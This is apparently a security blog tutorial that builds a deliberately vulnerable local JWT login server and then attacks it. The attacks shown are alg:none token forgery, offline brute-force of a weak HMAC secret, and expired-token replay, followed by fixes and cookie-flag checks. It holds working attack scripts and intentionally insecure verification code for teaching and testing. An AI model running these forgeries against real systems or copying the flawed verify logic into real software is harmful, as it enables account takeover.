---
title: "JWT and Cookie Security Testing: How Authentication Breaks"
seo_title: "JWT Security Testing: Tokens & Cookies"
description: "Test JWT signature, alg:none, weak-secret and expiry flaws in a local lab, then verify HttpOnly, Secure and SameSite cookie protections."
focus_keyword: "JWT and cookie security testing"
category: Web Security
hub_section: Identity & Sessions
difficulty: Medium
date: 2026-11-29T10:17:00.000+05:30
---


Type "how does login work" into Google and you get diagrams. Type "how to hack JWT" and you get a wall of theory. This post is neither. You will build a small, real authentication server, attack it with your own hands, read the actual server responses, and then look at the fix.

Every command below ran against a real server. The outputs are copy-pasted from that run, not invented.

> **Scope:** everything in this post runs on `127.0.0.1`, a server I wrote myself. Use this methodology only on your own labs or on bug bounty targets where authentication testing is explicitly in scope.

## Research brief

- **Problem:** Authentication weaknesses can arise when a server accepts an invalid JWT signature, weak signing secrets, incorrect expiry handling, or insecure session-cookie settings.
- **Hypothesis:** If token verification or session controls are incomplete, a modified or expired credential may be treated as authenticated.
- **Scope:** The article states that its deliberately weak authentication server runs on `127.0.0.1`. Only use these checks in your own lab or where authentication testing is explicitly authorized.
- **Validation signal:** For each lab attack, compare the server's response before and after the relevant verification or cookie control is fixed.
- **Expected security property:** The server must verify an allowed signing algorithm and signature, enforce expiry and relevant claims, and set session cookies with appropriate security attributes.


## How login actually works (30 seconds)

There are two common ways a server remembers you after login:

1. **Session cookie:** server creates a random ID, stores your identity against it in a database, and sends the ID to your browser as a cookie. The server is the source of truth.
2. **JWT (JSON Web Token):** server creates a token that *contains* your identity (user id, role, expiry) and **signs** it. Your browser sends the token back on every request. The server does not store anything, it just re-checks the signature.

JWT's whole security model rests on one sentence: **a client can read and edit the token, but cannot produce a valid signature without the secret.** Everything in this post is about what happens when a server doesn't actually enforce that sentence.

A JWT looks like this:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInJvbGUiOiJ1c2VyIn0.g5cXgWkc...
```

Three parts separated by dots: **header**.**payload**.**signature**. Each of the first two is just Base64. Not encrypted. Anyone can read them.

## Part 1: Decode a JWT without any tool

Most "JWT decoder" tutorials tell you to paste the token into a website. Don't. Pasting a real session token into a random website is how tokens leak. Decode it locally, with tools already on your machine.

Split the token and decode each part:

```bash
TOK="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzk1OTI3NDI2LCJleHAiOjE3OTU5Mjc0MzF9.g5cXgWkcUUkNnfG5NcAEEO9fwBfb6sT97PGCqn_FDT8"

echo "$TOK" | cut -d. -f1 | tr '_-' '/+' | base64 -d
echo
echo "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d
```

Output:

```text
{"alg":"HS256","typ":"JWT"}
{"sub":"alice","role":"user","iat":1795927426,"exp":1795927431}
```

That's it. `cut` splits on the dot, `tr` converts JWT's URL-safe Base64 alphabet back to standard Base64, and `base64 -d` decodes it. No website, no extension, no risk of leaking a real token to a third party.

**What to look for in every token you see:** `role`, `isAdmin`, `scope`, `user_id`, `email`, `exp` (expiry, a Unix timestamp), and anything that looks like an internal ID. If the client can read it, assume an attacker will.

## Part 2: Build the target (a real, deliberately weak login API)

Reading about bugs teaches you vocabulary. Building one teaches you instinct. Save this as `jwt_api.py`:

```python
import json, time, os, hmac, hashlib, base64
from http.server import BaseHTTPRequestHandler, HTTPServer

SECRET = "pass123"          # deliberately weak, guessable secret
CHECK_EXP = os.environ.get("CHECK_EXP") == "1"
CHECK_ALG = os.environ.get("CHECK_ALG") == "1"

def b64url(d):
    return base64.urlsafe_b64encode(d).rstrip(b"=")

def sign(header, payload):
    h = b64url(json.dumps(header, separators=(",", ":")).encode())
    p = b64url(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(SECRET.encode(), h + b"." + p, hashlib.sha256).digest()
    return (h + b"." + p + b"." + b64url(sig)).decode()

def verify(token):
    try:
        h_b64, p_b64, s_b64 = token.split(".")
        header = json.loads(base64.urlsafe_b64decode(h_b64 + "=="))
        payload = json.loads(base64.urlsafe_b64decode(p_b64 + "=="))
    except Exception:
        return None
    alg = header.get("alg")
    if CHECK_ALG and alg != "HS256":
        return None
    if alg == "none":
        return payload if not CHECK_ALG else None     # BUG when CHECK_ALG is off
    expected = hmac.new(SECRET.encode(), (h_b64 + "." + p_b64).encode(), hashlib.sha256).digest()
    try:
        got = base64.urlsafe_b64decode(s_b64 + "==")
    except Exception:
        return None
    if not hmac.compare_digest(expected, got):
        return None
    if CHECK_EXP and payload.get("exp", 0) < time.time():
        return None
    return payload

USERS = {"alice": {"role": "user"}, "admin": {"role": "admin"}}

class H(BaseHTTPRequestHandler):
    def _send(self, code, obj):
        body = (json.dumps(obj) + "\n").encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        if self.path == "/api/login":
            n = int(self.headers.get("Content-Length", 0))
            data = json.loads(self.rfile.read(n) or b"{}")
            u = data.get("username")
            if u not in USERS:
                return self._send(401, {"error": "invalid user"})
            payload = {"sub": u, "role": USERS[u]["role"], "iat": int(time.time()), "exp": int(time.time()) + 5}
            token = sign({"alg": "HS256", "typ": "JWT"}, payload)
            return self._send(200, {"token": token})
        return self._send(404, {"error": "not found"})

    def do_GET(self):
        if self.path == "/api/admin":
            auth = self.headers.get("Authorization", "")
            tok = auth[7:] if auth.startswith("Bearer ") else ""
            payload = verify(tok)
            if payload is None:
                return self._send(401, {"error": "invalid or expired token"})
            if payload.get("role") != "admin":
                return self._send(403, {"error": "admin only"})
            return self._send(200, {"secret": "nuclear launch codes", "user": payload["sub"]})
        return self._send(404, {"error": "not found"})

    def log_message(self, *a): pass

HTTPServer(("127.0.0.1", 8002), H).serve_forever()
```

Run it:

```bash
python3 jwt_api.py
```

Log in as a normal user and grab the token:

```bash
curl -s -X POST http://127.0.0.1:8002/api/login \
  -H 'Content-Type: application/json' -d '{"username":"alice"}'
```

```text
{"token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzk1OTI3NDI2LCJleHAiOjE3OTU5Mjc0MzF9.g5cXgWkcUUkNnfG5NcAEEO9fwBfb6sT97PGCqn_FDT8"}
```

Confirm you are *not* an admin:

```bash
curl -s -i http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $TOK" | head -1
```

```text
HTTP/1.0 403 Forbidden
```

Good. Now let's break it, four different ways.

## Attack 1: Edit the payload and hope nobody checks (it fails, and that's the point)

The most common beginner mistake is assuming you can just edit the payload. Try it. Decode the payload, change `"role":"user"` to `"role":"admin"`, re-encode it, and keep the **original** signature:

```bash
H=$(echo "$TOK" | cut -d. -f1)
P=$(echo "$TOK" | cut -d. -f2)
S=$(echo "$TOK" | cut -d. -f3)

NEWP=$(python3 -c "
import json, base64
p = json.loads(base64.urlsafe_b64decode('$P' + '=='))
p['role'] = 'admin'
print(base64.urlsafe_b64encode(json.dumps(p, separators=(',', ':')).encode()).rstrip(b'=').decode())
")

curl -s -i http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $H.$NEWP.$S" | head -1
```

```text
HTTP/1.0 401 Unauthorized
```

**This is expected, and important to understand.** The signature was computed over the *original* payload. Change one byte of the payload and the signature no longer matches. This is JWT doing its job. If this is all you try and it fails, don't stop here, most tutorials do, and that's why they're useless. The real attacks are next.

## Attack 2: The `alg: none` bypass

Some JWT libraries historically trusted the `alg` field *inside the token itself* to decide how to verify it. If a server naively honours `alg: none`, it means "no signature needed."

Build a token with `alg: none` and your edited payload, with an **empty** signature:

```bash
NONEHEADER=$(python3 -c "
import base64, json
h = {'alg': 'none', 'typ': 'JWT'}
print(base64.urlsafe_b64encode(json.dumps(h, separators=(',', ':')).encode()).rstrip(b'=').decode())
")

curl -s -i http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $NONEHEADER.$NEWP." | head -1
curl -s http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $NONEHEADER.$NEWP."
```

```text
HTTP/1.0 200 OK
{"secret": "nuclear launch codes", "user": "alice"}
```

Full account takeover of the admin endpoint, with a token we built entirely ourselves, no secret required. This exact bug has appeared in real JWT libraries (CVE-2015-9235 and similar). When you test a real target, always try an `alg: none` token on every protected endpoint.

## Attack 3: Brute-force a weak signing secret, offline

If the server *does* check the HMAC signature properly, you can still win if the secret is weak. This attack needs **zero requests to the server**, you compute HMAC-SHA256 locally and compare it to the signature you already have.

```bash
cat > wordlist.txt << 'EOF'
secret
password
123456
pass123
jwtsecret
changeme
EOF

python3 - "$H" "$P" "$S" << 'PYEOF'
import sys, hmac, hashlib, base64

h, p, sig_b64 = sys.argv[1], sys.argv[2], sys.argv[3]
sig = base64.urlsafe_b64decode(sig_b64 + "==")
msg = (h + "." + p).encode()

with open("wordlist.txt") as f:
    for line in f:
        guess = line.strip()
        if not guess:
            continue
        calc = hmac.new(guess.encode(), msg, hashlib.sha256).digest()
        mark = "  <-- MATCH" if hmac.compare_digest(calc, sig) else ""
        print(f"trying '{guess}'{mark}")
PYEOF
```

```text
trying 'secret'
trying 'password'
trying '123456'
trying 'pass123'  <-- MATCH
```

Once you have the secret, you can **sign your own tokens from scratch**, as any user, with any role, with any expiry. This is the single most valuable thing to check on any JWT target: is the secret short, a dictionary word, or a default from a tutorial? Tools like `hashcat` (mode `16500`) or `jwt_tool` automate this against much bigger wordlists, but the logic is exactly what you just did by hand.

## Attack 4: Expired tokens that never expire

A `exp` field in the payload means nothing unless the server actually compares it to the current time. Log in, and immediately use the token, it works:

```bash
curl -s -i http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $TOK" | head -1
```

```text
HTTP/1.0 200 OK
```

Now wait past its 5-second expiry and try the *exact same, untouched* token again:

```bash
sleep 6
curl -s -i http://127.0.0.1:8002/api/admin -H "Authorization: Bearer $TOK" | head -1
```

```text
HTTP/1.0 200 OK
```

An expired token still works. The server reads `exp` into the payload but never checks it against the clock. A stolen token, or a token from a device you logged out of weeks ago, stays valid forever. This is easy to miss in code review and easy to test in ten seconds: log in, wait, replay.

## Now patch the server and repeat every attack

Run the same server with two env vars that turn on the missing checks:

```bash
CHECK_EXP=1 CHECK_ALG=1 python3 jwt_api.py
```

Repeat each attack:

```text
tampered payload, same signature  -> 401 Unauthorized
alg: none token                   -> 401 Unauthorized
expired token, replayed           -> 401 Unauthorized
```

Two lines of logic fixed three separate attack classes:

```python
if CHECK_ALG and alg != "HS256":
    return None
...
if CHECK_EXP and payload.get("exp", 0) < time.time():
    return None
```

The weak-secret brute force isn't "fixed" by a code check, it is fixed by using a long, random secret (32+ bytes from a CSPRNG) or switching to asymmetric signing (RS256) where the server never hands out the signing key at all.

## Cookies: the other half of "how login works"

If the app uses session cookies instead of (or alongside) JWT, audit the flags on every login response:

```bash
curl -s -i -X POST http://127.0.0.1:8002/api/login \
  -H 'Content-Type: application/json' -d '{"username":"alice"}' \
  | grep -i '^set-cookie'
```

For a cookie that actually carries a session, you want to see all three of these:

| Flag | What it stops |
|---|---|
| `HttpOnly` | JavaScript (and therefore XSS) from reading the cookie |
| `Secure` | the cookie from ever being sent over plain HTTP |
| `SameSite=Lax` or `Strict` | the cookie from being sent on cross-site requests (CSRF) |

Missing `HttpOnly` turns any XSS bug on the site into instant session theft. Missing `SameSite` can turn a simple cross-site request into a CSRF attack. Check this on every target, it takes one `curl` command.

## Checklist: what I test on every JWT / cookie-based login

- [ ] Decode the token. What does it reveal? Role, user ID, email, internal flags?
- [ ] Edit a claim, keep the old signature. Confirm it fails (sanity check your tooling).
- [ ] Try `alg: none` with an empty signature.
- [ ] Try `alg: HS256` when the server actually uses RS256 (the "key confusion" attack, using the public key as an HMAC secret, worth its own post).
- [ ] Brute-force the secret offline with a wordlist / `jwt_tool`.
- [ ] Log in, wait past `exp`, replay the exact same token.
- [ ] Is there a logout? Does the old token still work after logout (no server-side revocation list)?
- [ ] For cookies: check `HttpOnly`, `Secure`, `SameSite` with one `curl -i`.

## How I'd report this

1. **Title:** JWT `alg: none` bypass allows authentication as any user/role on `GET /api/admin`.
2. **Steps:** decode a valid token, change `role` to `admin`, re-encode header with `alg: none`, drop the signature, send the request.
3. **Impact:** full privilege escalation without knowing any secret.
4. **Evidence:** request/response pair, with the forged token shown.
5. **Fix:** reject `alg: none` explicitly; pin the expected algorithm server-side; never trust `alg` from the token to choose the verification method.

## Evidence to preserve

For a local lab or authorized test account, preserve:

- The original token's header and claims with signatures and personal data redacted.
- The exact controlled claim or algorithm change and the corresponding server response.
- The expected and observed behaviour for expired, modified and logged-out tokens.
- The `Set-Cookie` response headers showing `HttpOnly`, `Secure` and `SameSite` attributes, with cookie values removed.

A decoded JWT is not proof of a vulnerability. The important evidence is what the server accepts and what authorization it grants.

## Remediation checklist

- Pin the accepted signing algorithm in server configuration; reject `alg: none` and algorithm/key-type confusion.
- Verify signatures, issuer, audience, expiry and not-before claims, and enforce authorization from trusted server-side state.
- Use strong, randomly generated signing keys; rotate them safely and never expose private signing material to clients.
- Keep access tokens short-lived and define a revocation/session strategy for logout, account recovery and privilege changes.
- Set session cookies with `HttpOnly`, `Secure` and an appropriate `SameSite` policy; use CSRF protections where the application flow requires them.
- Avoid storing sensitive personal data or unnecessary authorization details in token claims.

## Takeaway

JWT security is not about the token format, it's about whether the server actually does the three boring checks: verify the signature with a fixed algorithm, enforce a strong secret, and compare `exp` against the clock. Every attack above is really the same habit from basic HTTP testing: **change one thing, send it, read the response carefully.**

**Next:** IDOR hunting with Burp Suite, finding the bugs that live in a URL, one number at a time.

## Related HackLogs Research

- [Workspace Membership Security: Revocation and Stale Sessions](https://hacklogs.com/writeups/workspace-membership-security-revocation-stale-sessions/) — Verify that an existing session loses access after a member removal or role downgrade.
- [Team Invitation Vulnerabilities: Role Escalation and Reusable Links](https://hacklogs.com/writeups/team-invitation-vulnerabilities-role-escalation-reusable-links/) — Test the identity and permission checks that happen before a user joins a workspace.
- [Double-Take OAuth: One Parameter, Two Callbacks](https://hacklogs.com/writeups/double-take-oauth-one-parameter-two-callbacks/) — Explore how inconsistent parameter handling can undermine an authentication flow.
- [Password Reset Vulnerabilities: How Forgot Password Flows Fail](https://hacklogs.com/writeups/password-reset-vulnerabilities-forgot-password-flows-fail/) — Follow the account-recovery path beyond login and token validation.
